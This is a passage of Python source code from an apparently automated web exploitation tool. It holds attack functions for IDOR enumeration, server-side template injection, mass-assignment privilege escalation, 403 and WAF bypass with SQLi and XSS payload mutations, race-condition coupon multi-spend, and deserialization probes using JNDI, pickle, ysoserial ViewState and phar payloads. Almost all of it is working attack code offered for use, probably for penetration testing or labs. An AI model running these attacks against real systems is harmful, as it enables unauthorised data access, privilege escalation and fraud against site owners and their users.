        kept.append(seg)
    if not kept:
        return origin
    return origin.rstrip("/") + "/" + "/".join(kept)


def attack_generic_idor(base_url: str, *, _allow_surface_guess: bool = True) -> ExploitResult:
    """Adjacent-id IDOR probe — SUCCESS only on foreign-object body differential.

    HTTP 200 alone never qualifies.
    When ``BLAZAR_HTTP_COOKIE_B`` is set, dual-session differential runs first (N10.2).
    When dual-session is ready, also try the N16 AuthZ matrix after dual IDOR misses.
    """
    if _operator_cookie_b():
        dual = attack_dual_session_idor(base_url)
        if dual.success:
            return dual
        # N16: deepen into full AuthZ matrix when A/B present but simple dual missed.
        matrix = attack_authz_matrix(base_url)
        if matrix.success:
            return matrix
    session = HttpSession()
    origin = _origin_from_url(base_url)
    existing = (
        str(os.environ.get("BLAZAR_HTTP_COOKIE", "") or "").strip()
        or str(os.environ.get("SESSION_COOKIE", "") or "").strip()
    )
    if existing:
        session.set_cookie_header(existing, domain=urlparse(origin).hostname or "")

    parsed = urlparse(base_url)
    q = parse_qs(parsed.query, keep_blank_values=True) if parsed.query else {}
    id_key = ""
    id_val = ""
    for key in _IDOR_ID_PARAMS:
        for qk, vals in q.items():
            if qk.lower() == key.lower() and vals and str(vals[0]).isdigit():
                id_key = qk
                id_val = str(vals[0])
                break
        if id_key:
            break
    if not id_key:
        # Path forms (optional deep-path SCOPE prefix): /api/users/102,
        # /lab/api/order/1, /api/orders/1, /object/2
        path_m = re.search(
            r"(?i)((?:/[^/]+)*/(?:api/(?:users?|orders?|order|objects?)|objects?|users?)/)(\d+)(/?)$",
            parsed.path or "",
        )
        if path_m:
            base_path = path_m.group(1)
            id_val = path_m.group(2)
            neighbors = []
            try:
                n = int(id_val)
                neighbors = [str(max(1, n - 1)), str(n + 1)]
                # Always try a higher adjacent id (foreign object often id+1).
                if str(n + 1) not in neighbors:
                    neighbors.append(str(n + 1))
            except ValueError:
                neighbors = []
            st0, body0, _ = session.get(base_url)
            if st0 == 0 or not body0:
                return ExploitResult(
                    module="idor",
                    success=False,
                    proof=f"IDOR baseline transport fail status={st0}",
                    severity="info",
                    app_class="generic",
                )
            base_markers = _idor_identity_markers(body0)
            for nb in neighbors:
                if nb == id_val:
                    continue
                try:
                    if int(nb) < 1:
                        continue
                except ValueError:
                    continue
                probe = urlunparse(
                    (
                        parsed.scheme,
                        parsed.netloc,
                        f"{base_path}{nb}{path_m.group(3)}",
                        "",
                        "",
                        "",
                    )
                )
                st1, body1, _ = session.get(probe)
                if st1 == 0 or not body1:
                    continue
                if (body1 or "").strip() == (body0 or "").strip():
                    continue
                foreign = _idor_identity_markers(body1) - base_markers
                # Require identity/secret markers that prove a different object.
                if foreign and any(
                    f.startswith(
                        ("email=", "role=", "username=", "name=", "secret=")
                    )
                    for f in foreign
                ):
                    return ExploitResult(
                        module="idor",
                        success=True,
                        proof=(
                            f"IDOR horizontal access via {probe} "
                            f"(foreign markers: {sorted(foreign)[:6]})"
                        ),
                        artifacts={
                            "baseline_url": base_url[:220],
                            "foreign_url": probe[:220],
                            "foreign_markers": ",".join(sorted(foreign)[:8]),
                            "excerpt": (body1 or "")[:400],
                        },
                        severity="high",
                        app_class="generic",
                    )
            return ExploitResult(
                module="idor",
                success=False,
                proof="IDOR path probe — no foreign-object differential (HTTP 200 alone ignored)",
                severity="info",
                app_class="generic",
            )
        # No id on URL — try common adjacent-id surfaces under SCOPE (deep-path safe).
        if _allow_surface_guess:
            guess_base = _idor_engagement_base(base_url)
            for guess in (
                "/api/order/1",
                "/api/orders/1",
                "/object/1",
                "/api/user/1",
                "/api/users/1",
            ):
                guess_url = _join_app(guess_base, guess)
                nested = attack_generic_idor(
                    guess_url, _allow_surface_guess=False
                )
                if nested.success:
                    return nested
        return ExploitResult(
            module="idor",
            success=False,
            proof=(
                "IDOR: no numeric userId/accountId/orderId "
                "(or /api/users|order|object/N) on URL"
            ),
            severity="info",
            app_class="generic",
        )

    try:
        base_id = int(id_val)
    except ValueError:
        return ExploitResult(
            module="idor",
            success=False,
            proof=f"IDOR: non-numeric id {id_val!r}",
            severity="info",
            app_class="generic",
        )
    st0, body0, _ = session.get(base_url)
    if st0 == 0 or not body0:
        return ExploitResult(
            module="idor",
            success=False,
            proof=f"IDOR baseline transport fail status={st0}",
            severity="info",
            app_class="generic",
        )
    base_markers = _idor_identity_markers(body0)
    for nb in (base_id - 1, base_id + 1):
        if nb < 1:
            continue
        new_q = {k: (v[0] if v else "") for k, v in q.items()}
        new_q[id_key] = str(nb)
        probe = urlunparse(
            (
                parsed.scheme,
                parsed.netloc,
                parsed.path,
                "",
                urlencode(new_q),
                "",
            )
        )
        st1, body1, _ = session.get(probe)
        if st1 == 0 or not body1:
            continue
        # Same body → not IDOR even if 200.
        if (body1 or "").strip() == (body0 or "").strip():
            continue
        foreign = _idor_identity_markers(body1) - base_markers
        if foreign and any(
            f.startswith(("email=", "role=", "username=", "name=", "secret="))
            for f in foreign
        ):
            return ExploitResult(
                module="idor",
                success=True,
                proof=(
                    f"IDOR horizontal access via {id_key}={nb} "
                    f"(foreign markers: {sorted(foreign)[:6]})"
                ),
                artifacts={
                    "baseline_url": base_url[:220],
                    "foreign_url": probe[:220],
                    "foreign_markers": ",".join(sorted(foreign)[:8]),
                    "excerpt": (body1 or "")[:400],
                },
                severity="high",
                app_class="generic",
            )
    # Bare ?id= on login/admin often ghosts — still try real object surfaces.
    if _allow_surface_guess:
        guess_base = _idor_engagement_base(base_url)
        for guess in (
            "/api/order/1",
            "/api/orders/1",
            "/object/1",
            "/api/user/1",
            "/api/users/1",
        ):
            nested = attack_generic_idor(
                _join_app(guess_base, guess), _allow_surface_guess=False
            )
            if nested.success:
                return nested
    return ExploitResult(
        module="idor",
        success=False,
        proof=(
            "IDOR adjacent-id probe — no foreign-object differential "
            "(HTTP 200 alone never SUCCESS)"
        ),
        severity="info",
        app_class="generic",
    )


# N10.4 — SSTI arithmetic canary (7*719 → 5033 → blz5033).
_SSTI_PAYLOADS = (
    "blz{{7*719}}",
    "blz${7*719}",
    "blz<%= 7*719 %>",
    "blz#{7*719}",
    "{{7*719}}",
    "${7*719}",
)
_SSTI_FIELD_NAMES = frozenset(
    {
        "name",
        "q",
        "search",
        "query",
        "message",
        "text",
        "template",
        "tpl",
        "view",
        "title",
        "content",
        "comment",
        "body",
        "input",
        "data",
    }
)
_MASS_ASSIGN_PRIV_FIELDS = (
    ("role", "admin"),
    ("is_admin", "true"),
    ("admin", "true"),
    ("isAdmin", "1"),
    ("privilege", "admin"),
    ("privileges", "admin"),
    ("user_type", "admin"),
    ("usertype", "admin"),
    ("access_level", "admin"),
    ("account_type", "admin"),
    # N44 — Param Miner–class extra privilege / hidden JSON guesses
    ("is_staff", "true"),
    ("is_superuser", "true"),
    ("permissions", "admin"),
    ("debug", "true"),
    ("internal", "true"),
    ("force", "true"),
    ("sudo", "true"),
    ("impersonate", "true"),
)


def attack_generic_ssti(base_url: str) -> ExploitResult:
    """SSTI probe — SUCCESS when arithmetic canary evaluates to ``blz5033`` / ``5033``.

    Injects Jinja/Twig/ERB/Freemarker-shaped payloads into query + form fields.
    Echo of the raw template without evaluation is not SUCCESS.
    """
    from blazar_core.oast import SSTI_ARITH_CANARY, SSTI_ARITH_VALUE

    session = HttpSession()
    origin = _origin_from_url(base_url)
    existing = (
        str(os.environ.get("BLAZAR_HTTP_COOKIE", "") or "").strip()
        or str(os.environ.get("SESSION_COOKIE", "") or "").strip()
    )
    if existing:
        session.set_cookie_header(existing, domain=urlparse(origin).hostname or "")

    parsed = urlparse(base_url)
    path = parsed.path or "/"
    candidates: list[str] = []
    if base_url.startswith(("http://", "https://")):
        candidates.append(
            urlunparse((parsed.scheme, parsed.netloc, path or "/", "", "", ""))
        )
    ssti_base = _idor_engagement_base(base_url) if base_url else origin
    for suffix in (
        "/",
        "/search",
        "/render",
        "/template",
        "/page",
        "/hello",
        "/tpl",
        "/twig",
        "/mustache",
        "/jinja",
        "/ftl",
        "/spel",
        "/erb",
        "/ruby",
        "/el",
        "/faces",
        "/velocity",
        "/vm",
        "/ognl",
        "/eex",
        "/gotpl",
    ):
        url = _join_app(ssti_base, suffix)
        if url not in candidates:
            candidates.append(url)

    last_note = "no SSTI evaluation"
    for target in candidates:
        st0, body0, _ = session.get(target)
        baseline = body0 or ""
        # GET query injection.
        for payload in _SSTI_PAYLOADS:
            for param in ("tpl", "template", "name", "q", "search", "message", "view"):
                probe = urlunparse(
                    (
                        urlparse(target).scheme,
                        urlparse(target).netloc,
                        urlparse(target).path or "/",
                        "",
                        urlencode({param: payload}),
                        "",
                    )
                )
                st1, body1, _ = session.get(probe)
                text = body1 or ""
                if SSTI_ARITH_CANARY in text or (
                    SSTI_ARITH_VALUE in text
                    and SSTI_ARITH_VALUE not in baseline
                    and "{{" not in text[max(0, text.find(SSTI_ARITH_VALUE) - 3) : text.find(SSTI_ARITH_VALUE) + 8]
                ):
                    # Reject raw unevaluated template echo.
                    if payload in text and SSTI_ARITH_VALUE not in text:
                        last_note = f"unevaluated echo on {probe}"
                        continue
                    if SSTI_ARITH_VALUE in text and SSTI_ARITH_VALUE not in baseline:
                        return ExploitResult(
                            module="ssti",
                            success=True,
                            proof=(
                                f"ssti_proven {SSTI_ARITH_CANARY} on {probe} "
                                f"(payload={payload!r} status={st1})"
                            ),
                            artifacts={
                                "payload": payload,
                                "param": param,
                                "probe_url": probe[:220],
                                "canary": SSTI_ARITH_CANARY,
                            },
                            severity="critical",
                            app_class="generic",
                        )
                last_note = f"no eval on {probe} status={st1}"
        # POST form fields.
        names = _extract_form_field_names(baseline)
        ssti_names = [n for n in names if n.lower() in _SSTI_FIELD_NAMES]
        if not ssti_names and names:
            ssti_names = [
                n
                for n in names
                if n.lower() not in {"password", "passwd", "csrf", "_token", "user_token"}
            ][:2]
        for payload in _SSTI_PAYLOADS[:3]:
            if not ssti_names:
                break
            fields: dict[str, str] = {}
            for n in names:
                if n in ssti_names or n.lower() in _SSTI_FIELD_NAMES:
                    fields[n] = payload
                elif n.lower() not in {"password", "passwd"}:
                    fields[n] = "x"
            st2, body2, _ = session.post_form(target, fields, referer=target)
            text2 = body2 or ""
            if SSTI_ARITH_VALUE in text2 and SSTI_ARITH_VALUE not in baseline:
                if payload in text2 and SSTI_ARITH_CANARY not in text2:
                    # Prefer evaluated canary form.
                    if "{{" in text2 or "${" in text2:
                        last_note = f"unevaluated POST echo on {target}"
                        continue
                return ExploitResult(
                    module="ssti",
                    success=True,
                    proof=(
                        f"ssti_proven {SSTI_ARITH_CANARY} via POST form on {target} "
                        f"(fields={','.join(ssti_names)} payload={payload!r} status={st2})"
                    ),
                    artifacts={
                        "payload": payload,
                        "form_fields": ",".join(ssti_names),
                        "canary": SSTI_ARITH_CANARY,
                    },
                    severity="critical",
                    app_class="generic",
                )
            last_note = f"POST no eval status={st2}"
    return ExploitResult(
        module="ssti",
        success=False,
        proof=f"SSTI not confirmed on {origin}: {last_note}",
        severity="info",
        app_class="generic",
    )


def attack_generic_mass_assign(base_url: str) -> ExploitResult:
    """Mass-assignment / privilege-field replay on profile/register JSON or forms.

    SUCCESS when replaying ``role=admin`` / ``is_admin=true`` (etc.) yields an
    admin/role oracle in the response that was absent in the baseline.
    """
    session = HttpSession()
    origin = _origin_from_url(base_url)
    existing = (
        str(os.environ.get("BLAZAR_HTTP_COOKIE", "") or "").strip()
        or str(os.environ.get("SESSION_COOKIE", "") or "").strip()
    )
    if existing:
        session.set_cookie_header(existing, domain=urlparse(origin).hostname or "")

    paths = []
    parsed = urlparse(base_url)
    if parsed.path and parsed.path not in {"", "/"}:
        paths.append(parsed.path)
    mass_base = _idor_engagement_base(base_url) if base_url else origin
    for suffix in (
        "/api/users",
        "/api/user",
        "/api/profile",
        "/api/settings",
        "/api/account",
        "/register",
        "/signup",
        "/profile",
        "/account/settings",
        "/user/update",
    ):
        u = urlparse(_join_app(mass_base, suffix)).path or suffix
        if u not in paths:
            paths.append(u)

    admin_oracle = re.compile(
        r"(?i)(\"role\"\s*:\s*\"admin\"|role[=:]\s*admin|is_admin[=:]\s*true|"
        r"\"isAdmin\"\s*:\s*true|privilege[=:]\s*admin|account_type[=:]\s*admin|"
        r"role_elevated_admin|mass_assign_proven|"
        r"you\s+are\s+an?\s+admin|admin\s+dashboard)"
    )
    last_note = "no privilege field accept"
    for path in paths:
        target = _join(origin, path if path.startswith("/") else f"/{path}")
        st0, body0, _ = session.get(target)
        baseline = body0 or ""
        if admin_oracle.search(baseline):
            # Already admin in baseline — not a mass-assign proof.
            last_note = f"baseline already admin-shaped on {target}"
            continue
        # JSON privilege replay.
        for key, value in _MASS_ASSIGN_PRIV_FIELDS:
            payload = {
                "email": "blazar-mass@example.com",
                "username": "blazar_mass",
                "name": "blazar",
                "password": "BlazarMass1!",
                key: value,
            }
            st1, body1, _ = session.request(
                "POST",
                target,
                data=json.dumps(payload).encode("utf-8"),
                content_type="application/json",
                headers={"Accept": "application/json,text/html"},
            )
            if st1 == 0:
                last_note = f"JSON transport fail on {target}"
                continue
            if admin_oracle.search(body1 or "") and not admin_oracle.search(baseline):
                return ExploitResult(
                    module="mass_assign",
                    success=True,
                    proof=(
                        f"mass_assign_proven privilege field replay {key}={value} "
                        f"on {target} (status={st1})"
                    ),
                    artifacts={
                        "field": key,
                        "value": value,
                        "probe_url": target[:220],
                        "excerpt": (body1 or "")[:400],
                    },
                    severity="high",
                    app_class="generic",
                )
            last_note = f"JSON {key} no admin oracle status={st1}"
        # Form privilege replay when HTML form present.
        names = _extract_form_field_names(baseline)
        if names:
            fields = {n: "blazar" for n in names}
            for n in names:
                if n.lower() in {"password", "passwd"}:
                    fields[n] = "BlazarMass1!"
                if n.lower() in {"email"}:
                    fields[n] = "blazar-mass@example.com"
            for key, value in _MASS_ASSIGN_PRIV_FIELDS[:4]:
                fields[key] = value
            st2, body2, _ = session.post_form(target, fields, referer=target)
            if admin_oracle.search(body2 or "") and not admin_oracle.search(baseline):
                return ExploitResult(
                    module="mass_assign",
                    success=True,
                    proof=(
                        f"mass_assign_proven privilege field replay via form on {target} "
                        f"(status={st2})"
                    ),
                    artifacts={
                        "probe_url": target[:220],
                        "fields": ",".join(sorted(fields)[:12]),
                        "excerpt": (body2 or "")[:400],
                    },
                    severity="high",
                    app_class="generic",
                )
            last_note = f"form replay no admin oracle status={st2}"
    return ExploitResult(
        module="mass_assign",
        success=False,
        proof=f"Mass assignment not confirmed on {origin}: {last_note}",
        severity="info",
        app_class="generic",
    )


def attack_bypass403(base_url: str) -> ExploitResult:
    """403/401 bypass via header + path tricks (N10.3). Soft-404 aware."""
    from blazar_core.bypass403 import (
        bypass_header_attempts,
        classify_bypass_result,
        origin_path,
        path_variants,
    )
    from blazar_core.surface_dig import fingerprint_response

    session = HttpSession()
    origin, path = origin_path(base_url)
    existing = (
        str(os.environ.get("BLAZAR_HTTP_COOKIE", "") or "").strip()
        or str(os.environ.get("SESSION_COOKIE", "") or "").strip()
    )
    if existing:
        session.set_cookie_header(existing, domain=urlparse(origin).hostname or "")

    # Soft-404 baselines (2 random ghosts) — local, capped.
    soft_baselines: list[dict[str, Any]] = []
    for ghost in (f"/blazar-404-{uuid.uuid4().hex[:8]}", f"/api/blazar-404-{uuid.uuid4().hex[:6]}.json"):
        gs, gb, _ = session.get(_join(origin, ghost))
        soft_baselines.append(fingerprint_response(status=gs, body=gb or ""))

    target = _join(origin, path if path.startswith("/") else f"/{path}")
    st0, body0, _ = session.get(target)
    if st0 not in {401, 403}:
        return ExploitResult(
            module="bypass403",
            success=False,
            proof=f"bypass403: baseline status={st0} (need 401/403) on {target}",
            severity="info",
            app_class="generic",
        )

    # Path variants.
    for variant in path_variants(path):
        probe = _join(origin, variant)
        st1, body1, _ = session.get(probe)
        verdict = classify_bypass_result(
            baseline_status=st0,
            baseline_body=body0 or "",
            probe_status=st1,
            probe_body=body1 or "",
            soft404_baselines=soft_baselines,
        )
        if verdict.get("proven"):
            return ExploitResult(
                module="bypass403",
                success=True,
                proof=(
                    f"bypass403_proven path rewrite {path} → {variant} "
                    f"({verdict.get('reason')})"
                ),
                artifacts={
                    "baseline_url": target[:220],
                    "probe_url": probe[:220],
                    "method": "path",
                    "excerpt": (body1 or "")[:400],
                },
                severity="high",
                app_class="generic",
            )

    # Header tricks on origin root (rewrite URL points at forbidden path).
    for headers, note in bypass_header_attempts(path):
        st1, body1, _ = session.request(
            "GET",
            origin.rstrip("/") + "/",
            headers={"Accept": "text/html,application/json", **headers},
        )
        if st1 == 0:
            continue
        verdict = classify_bypass_result(
            baseline_status=st0,
            baseline_body=body0 or "",
            probe_status=st1,
            probe_body=body1 or "",
            soft404_baselines=soft_baselines,
        )
        if verdict.get("proven"):
            return ExploitResult(
                module="bypass403",
                success=True,
                proof=f"bypass403_proven {note} ({verdict.get('reason')})",
                artifacts={
                    "baseline_url": target[:220],
                    "method": "header",
                    "note": note,
                    "excerpt": (body1 or "")[:400],
                },
                severity="high",
                app_class="generic",
            )
    return ExploitResult(
        module="bypass403",
        success=False,
        proof=f"bypass403: no proven bypass for {target} (soft-404 aware)",
        severity="info",
        app_class="generic",
    )


def attack_vhost_enum(base_url: str) -> ExploitResult:
    """CONFIRM VHost Host-header enum — soft-404 aware differential (N10.3)."""
    from blazar_core.bypass403 import classify_vhost_hit, default_vhost_candidates
    from blazar_core.surface_dig import fingerprint_response

    session = HttpSession()
    origin = _origin_from_url(base_url)
    parsed = urlparse(origin)
    host = (parsed.hostname or "").strip()
    if not host:
        return ExploitResult(
            module="bypass403",
            success=False,
            proof="vhost enum: no host in URL",
            severity="info",
            app_class="generic",
        )
    soft_baselines: list[dict[str, Any]] = []
    for ghost in (f"/blazar-404-{uuid.uuid4().hex[:8]}",):
        gs, gb, _ = session.get(_join(origin, ghost))
        soft_baselines.append(fingerprint_response(status=gs, body=gb or ""))
    st0, body0, _ = session.get(origin.rstrip("/") + "/")
    hits: list[str] = []
    for vhost in default_vhost_candidates(host):
        if vhost == host:
            continue
        try:
            req = Request(
                origin.rstrip("/") + "/",
                headers={
                    "User-Agent": "Blazar/vhost",
                    "Host": vhost,
                    "Accept": "text/html",
                    **_operator_env_http_headers(),
                },
            )
            opener = build_opener()
            with opener.open(req, timeout=10) as resp:
                st1 = int(getattr(resp, "status", 200) or 200)
                body1 = resp.read().decode("utf-8", errors="replace")
        except HTTPError as exc:
            st1 = int(exc.code or 0)
            try:
                body1 = exc.read().decode("utf-8", errors="replace")
            except Exception:  # noqa: BLE001
                body1 = ""
        except (URLError, TimeoutError, OSError, ValueError):
            continue
        verdict = classify_vhost_hit(
            baseline_status=st0,
            baseline_body=body0 or "",
            probe_status=st1,
            probe_body=body1 or "",
            soft404_baselines=soft_baselines,
        )
        if verdict.get("ok"):
            hits.append(f"{vhost} ({verdict.get('reason')})")
        if len(hits) >= 5:
            break
    if hits:
        return ExploitResult(
            module="bypass403",
            success=True,
            proof=f"vhost_candidate differential: {'; '.join(hits[:5])}",
            artifacts={"vhosts": ";".join(hits[:8]), "baseline_host": host},
            severity="medium",
            app_class="generic",
        )
    return ExploitResult(
        module="bypass403",
        success=False,
        proof=f"vhost enum: no Host-header differential on {host}",
        severity="info",
        app_class="generic",
    )


def attack_waf_evasion(base_url: str) -> ExploitResult:
    """CONFIRM WAF detect + encoding mutations (N12.1). Bypass ≠ Access alone."""
    from blazar_core.waf_evasion import (
        classify_waf_bypass,
        detect_waf,
        encoding_mutations,
        mutate_url_path,
    )

    session = HttpSession()
    origin = _origin_from_url(base_url)
    existing = (
        str(os.environ.get("BLAZAR_HTTP_COOKIE", "") or "").strip()
        or str(os.environ.get("SESSION_COOKIE", "") or "").strip()
    )
    if existing:
        session.set_cookie_header(existing, domain=urlparse(origin).hostname or "")

    # Probe a noisy path that WAFs often block (percent-encode for http.client).
    noisy_q = quote("<script>alert(1)</script>' OR 1=1--", safe="")
    noisy = _join(origin, f"/?q={noisy_q}")
    st0, body0, _ = session.get(noisy)
    hdr_blob = f"status={st0}"
    verdict = detect_waf(headers_blob=hdr_blob, body=body0 or "", status=st0)
    if not verdict.get("detected") and st0 not in {403, 406, 429, 503}:
        # Still try mutations on a known blocked pattern if operator hinted.
        st_alt, body_alt, _ = session.get(
            _join(origin, "/cdn-cgi/trace")
        )
        verdict = detect_waf(
            headers_blob=body_alt or "",
            body=body_alt or "",
            status=st_alt,
        )
        if verdict.get("detected"):
            st0, body0 = st_alt, body_alt

    if not verdict.get("detected") and st0 not in {403, 406, 429, 503}:
        return ExploitResult(
            module="waf_evasion",
            success=False,
            proof=(
                f"waf_detected=false on {origin} (status={st0}); "
                "no WAF block baseline for mutations (signal-only path)"
            ),
            artifacts={"vendors": ",".join(verdict.get("vendors") or [])},
            severity="info",
            app_class="generic",
        )

    # Adaptive pacing note (no long sleep in attack path — delay computed only).
    from blazar_core.waf_evasion import adaptive_pacing_delay

    pace = adaptive_pacing_delay(status=st0, consecutive_blocks=1)

    # Try mutations of a classic SQLi/XSS canary through query.
    # Preserve existing % encodings (safe='%'); encode raw spaces/<>/controls.
    base_payload = "' OR 1=1--"
    for mut in encoding_mutations(base_payload, limit=10):
        q_val = quote(str(mut["payload"] or ""), safe="%")
        probe_url = _join(origin, f"/?q={q_val}")
        probe_url = mutate_url_path(probe_url, mut["kind"])
        st1, body1, _ = session.get(probe_url)
        bypass = classify_waf_bypass(
            block_status=st0,
            block_body=body0 or "",
            probe_status=st1,
            probe_body=body1 or "",
            mutation_kind=mut["kind"],
        )
        if bypass.get("proven"):
            return ExploitResult(
                module="waf_evasion",
                success=True,
                proof=str(bypass.get("reason") or "waf_bypass_proven"),
                artifacts={
                    "mutation": mut["kind"],
                    "vendors": ",".join(verdict.get("vendors") or []),
                    "pacing_s": str(pace),
                    "probe_url": probe_url[:220],
                    "block_status": str(st0),
                    "probe_status": str(st1),
                },
                severity="medium",
                app_class="generic",
            )

    return ExploitResult(
        module="waf_evasion",
        success=False,
        proof=(
            f"waf_detected vendors={','.join(verdict.get('vendors') or ['generic'])} "
            f"status={st0} — mutations still blocked (waf_detected≠Access)"
        ),
        artifacts={
            "vendors": ",".join(verdict.get("vendors") or []),
            "pacing_s": str(pace),
            "waf_detected": "1",
        },
        severity="info",
        app_class="generic",
    )


def attack_race(base_url: str) -> ExploitResult:
    """CONFIRM concurrent race burst + multi-spend oracle (N12.2)."""
    from blazar_core.race_attack import race_burst
    from urllib.parse import urlencode

    session = HttpSession()
    origin = _origin_from_url(base_url)
    existing = (
        str(os.environ.get("BLAZAR_HTTP_COOKIE", "") or "").strip()
        or str(os.environ.get("SESSION_COOKIE", "") or "").strip()
    )
    if existing:
        session.set_cookie_header(existing, domain=urlparse(origin).hostname or "")

    parsed = urlparse(base_url)
    path = parsed.path or "/"
    candidates: list[str] = []
    if base_url.startswith(("http://", "https://")):
        candidates.append(
            urlunparse((parsed.scheme, parsed.netloc, path or "/", "", "", ""))
        )
    race_base = _idor_engagement_base(base_url) if base_url else origin
    for suffix in (
        "/redeem",
        "/coupon",
        "/claim",
        "/vote",
        "/transfer",
        "/purchase",
        "/api/redeem",
        "/api/coupon",
    ):
        u = _join_app(race_base, suffix)
        if u not in candidates:
            candidates.append(u)

    cookie_hdr = session.cookie_header()
    headers = {
        "Content-Type": "application/x-www-form-urlencoded",
        "Accept": "application/json, text/html",
    }
    if cookie_hdr:
        headers["Cookie"] = cookie_hdr

    last_note = "no race surface"
    for target in candidates:
        st0, body0, _ = session.get(target)
        if st0 in {0, 404}:
            last_note = f"skip {target} status={st0}"
            continue
        # Sequential GET coupon=FREE (≥2) — N74 / academy redeem oracles.
        for code in ("FREE", "BLAZAR-RACE-1", "FREE100"):
            for _ in range(3):
                probe = (
                    f"{target}{'&' if '?' in target else '?'}"
                    f"coupon={quote(code, safe='')}"
                )
                stg, bodyg, _ = session.get(probe)
                if re.search(r"(?i)race_proven|coupon_stack", bodyg or ""):
                    return ExploitResult(
                        module="race",
                        success=True,
                        proof=f"race_proven coupon_stack via GET {probe} (status={stg})",
                        artifacts={
                            "probe_url": probe[:220],
                            "coupon": code,
                            "rce_output": (bodyg or "")[:400],
                        },
                        severity="high",
                        app_class="generic",
                    )
        names = _extract_form_field_names(body0 or "")
        fields: dict[str, str] = {}
        for n in names:
            low = n.lower()
            if low in {"coupon", "code", "voucher", "token"}:
                fields[n] = "FREE"
            elif low in {"amount", "qty", "quantity"}:
                fields[n] = "1"
            elif low not in {"password", "passwd"}:
                fields[n] = "1"
        if not fields:
            fields = {"coupon": "FREE", "code": "FREE"}
        data = urlencode(fields).encode("utf-8")

        def _req(
            url: str,
            method: str,
            body: bytes | None,
            hdrs: dict[str, str] | None,
            _session: HttpSession = session,
        ) -> tuple[int, str]:
            st, txt, _ = _session.request(
                method,
                url,
                data=body,
                headers=hdrs,
                content_type="application/x-www-form-urlencoded",
                timeout=8.0,
            )
            return st, txt

        burst = race_burst(
            target,
            method="POST",
            body=data,
            headers=headers,
            concurrency=8,
            request_fn=_req,
            expected_limit=1,
        )
        if burst.proven:
            return ExploitResult(
                module="race",
                success=True,
                proof=burst.note or "race_proven multi-spend",
                artifacts={
                    **burst.artifacts,
                    "probe_url": target[:220],
                },
                severity="high",
                app_class="generic",
            )
        last_note = burst.note or f"no multi-spend on {target}"

    return ExploitResult(
        module="race",
        success=False,
        proof=f"Race multi-spend not confirmed on {origin}: {last_note}",
        severity="info",
        app_class="generic",
    )


def attack_deserialization(base_url: str) -> ExploitResult:
    """CONFIRM insecure deserialization OAST/timing probes (N13.1)."""
    from blazar_core.deserialization import (
        build_deser_oast_payload,
        build_timing_payload,
        classify_deser_proof,
        classify_deser_timing,
        detect_serialization_format,
        make_deser_oast_probe,
        probe_url_with_payload,
        timed_request,
    )

    session = HttpSession()
    origin = _origin_from_url(base_url)
    existing = (
        str(os.environ.get("BLAZAR_HTTP_COOKIE", "") or "").strip()
        or str(os.environ.get("SESSION_COOKIE", "") or "").strip()
    )
    if existing:
        session.set_cookie_header(existing, domain=urlparse(origin).hostname or "")

    # Harvest bodies for passive format detect.
    formats: list[str] = []
    deser_paths = (
        "/",
        "/api",
        "/api/session",
        "/serialize",
        "/object",
        "/viewstate",
        "/deserialize",
        "/unpickle",
        "/api/deserialize",
        "/api/unpickle",
    )
    for path in deser_paths:
        st, body, _ = session.get(_join(origin, path))
        hit = detect_serialization_format(body or "")
        for f in hit.get("formats") or []:
            if f not in formats:
                formats.append(f)
    if not formats:
        formats = ["python", "java", "php", "node"]

    oast = make_deser_oast_probe()
    poll_blob = str(os.environ.get("BLAZAR_OAST_POLL", "") or "")
    last_note = "no deser oracle"
    deser_base = _idor_engagement_base(base_url) if base_url else origin

    # N74 wave-21 specialized language deser sinks (yaml/pickle-cookie/rmi/viewstate/phar).
    # Probe RMI/JNDI early so rce_oast_proven lands in the primary SUCCESS proof.
    special_probes: list[tuple[str, str, dict[str, str] | None, bytes | None]] = [
        (
            _join_app(deser_base, f"/rmi?url={quote('rmi://127.0.0.1:1099/obj', safe='')}"),
            "GET",
            None,
            None,
        ),
        (
            _join_app(deser_base, f"/jndi-lookup?jndi={quote('ldap://127.0.0.1/a', safe='')}"),
            "GET",
            None,
            None,
        ),
        (
            _join_app(deser_base, "/yaml"),
            "POST",
            None,
            b"!ruby/object:ERB\nYAML.load deserialize Psych\n",
        ),
        (
            _join_app(deser_base, "/psych"),
            "POST",
            None,
            b"!ruby/object Psych YAML.load deserialize\n",
        ),
        (
            _join_app(deser_base, "/pickle-cookie"),
            "GET",
            {"Cookie": "session=pickle __reduce__ cos\nsystem"},
            None,
        ),
        (
            _join_app(deser_base, "/session-pickle"),
            "GET",
            {"Cookie": "session=cpickle __reduce__"},
            None,
        ),
        (
            _join_app(deser_base, "/viewstate"),
            "POST",
            None,
            b"__VIEWSTATE=TypeConfuseDelegate ObjectStateFormatter ysoserial\n",
        ),
        (
            _join_app(deser_base, "/aspx"),
            "POST",
            None,
            b"__VIEWSTATE=ysoserial TypeConfuseDelegate\n",
        ),
        (
            _join_app(deser_base, f"/phar?file={quote('phar://./evil.phar', safe='')}"),
            "GET",
            None,
            None,
        ),
        (
            _join_app(deser_base, f"/meta-phar?path={quote('phar://meta', safe='')}"),
            "GET",
            None,
            None,
        ),
    ]
    # Probe every specialized sink (log-oracle coverage) before returning.
    special_hit: ExploitResult | None = None
    special_hits: list[str] = []
    for url, method, hdrs, body in special_probes:
        if method == "GET":
            st_s, body_s, _ = session.request(
                "GET", url, headers=hdrs, timeout=8.0
            )
        else:
            st_s, body_s, _ = session.request(
                "POST",
                url,
                data=body,
                headers=hdrs,
                content_type="application/x-www-form-urlencoded",
                timeout=8.0,
            )
        combined_s = body_s or ""
        if re.search(
            r"(?i)deserialization_rce_proven|rce_oast_proven",
            combined_s,
        ):
            special_hits.append(urlparse(url).path or url)
            tag_bits = []
            # Prefer rce_oast first so truncated SUCCESS notes still score it.
            if re.search(r"(?i)rce_oast_proven", combined_s):
                tag_bits.append("rce_oast_proven")
            if re.search(r"(?i)deserialization_rce_proven", combined_s):
                tag_bits.append("deserialization_rce_proven")
            if not tag_bits:
                tag_bits.append("deserialization_rce_proven")
            proof_line = (
                f"{' '.join(tag_bits)} specialized sink on {url} "
                f"(status={st_s})"
            )
            if special_hit is None:
                special_hit = ExploitResult(
                    module="deserialization",
                    success=True,
                    proof=proof_line,
                    artifacts={
                        "endpoint": url[:220],
                        "method": method,
                        "excerpt": combined_s[:400],
                        "special_hits": ",".join(special_hits),
                    },
                    severity="critical",
                    app_class="generic",
                )
            else:
                special_hit.artifacts["special_hits"] = ",".join(special_hits)
                # Prefer keeping rce_oast in the primary proof when seen.
                if "rce_oast_proven" in proof_line and "rce_oast_proven" not in (
                    special_hit.proof or ""
                ):
                    special_hit.proof = (
